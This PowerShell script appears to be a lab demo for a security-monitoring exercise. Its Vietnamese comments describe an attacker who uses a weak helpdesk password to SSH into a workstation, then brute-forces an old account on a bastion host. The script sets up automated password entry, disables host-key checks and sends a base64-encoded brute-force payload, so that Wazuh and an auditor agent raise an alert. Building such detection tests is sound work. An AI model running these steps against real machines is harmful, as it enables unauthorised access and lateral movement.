# Kịch bản 3 (01/12/2026): kẻ tấn công từ Internet chiếm máy trạm IT ws-01 rồi di chuyển ngang sang bastion jump-01.
#   Bước 1: đăng nhập SSH vào ws-01 bằng tài khoản quản trị phụ helpdesk mật khẩu yếu 123456 (lỗi gài WIN-005, firewall
#           profile Public tắt WIN-004).
#   Bước 2: từ ws-01 dò mật khẩu olddev (tài khoản cũ chưa khoá, ACC-001) trên jump-01 qua luồng F7 ĐƯỢC PHÉP.
# Wazuh trên jump-01 báo dò mật khẩu từ 10.10.10.51 -> Auditor tự kiểm toán; policy_check: luồng hợp lệ (F7), nguồn là máy
# nội bộ -> agent phải giải thích máy nguồn có thể đã bị chiếm (lỗi trên ws-01) và lỗi trên jump-01 giúp tấn công.
# Chạy trên laptop (Windows), PowerShell, cùng thư mục với ws01_bruteforce.ps1:
#   powershell -ExecutionPolicy Bypass -File demo_attack_ws01.ps1
# Chỉ dùng trong lab.
param([string]$Ws = "10.10.10.51", [string]$User = "helpdesk", [string]$Password = "123456")

$remote = Get-Content -Raw -Encoding UTF8 (Join-Path $PSScriptRoot "ws01_bruteforce.ps1")
$enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($remote))
$ask = Join-Path $env:TEMP "sa_ap_hd.cmd"
Set-Content -Path $ask -Value "@echo $Password" -Encoding ascii
$env:SSH_ASKPASS = $ask; $env:SSH_ASKPASS_REQUIRE = "force"; $env:DISPLAY = "localhost:0"
try {
    Write-Host "[Internet -> ws-01] Dang nhap $User@$Ws bang mat khau yeu ..." -ForegroundColor Yellow
    # -n: không chuyển stdin sang ws-01 (powershell.exe ở đầu kia sẽ chờ stdin nếu nó còn mở)
    ssh -n -o StrictHostKeyChecking=no -o UserKnownHostsFile=NUL -o PubkeyAuthentication=no `
        -o PreferredAuthentications=password,keyboard-interactive -o NumberOfPasswordPrompts=1 `
        -o ConnectTimeout=8 "$User@$Ws" "powershell -NoProfile -NonInteractive -EncodedCommand $enc"
} finally {
    Remove-Item $ask -ErrorAction SilentlyContinue
    Remove-Item Env:SSH_ASKPASS, Env:SSH_ASKPASS_REQUIRE, Env:DISPLAY -ErrorAction SilentlyContinue
}
Write-Host "Xong. Cho ~30 giay: Telegram bao 'Wazuh canh bao' tren jump-01 (tu 10.10.10.51)." -ForegroundColor Green
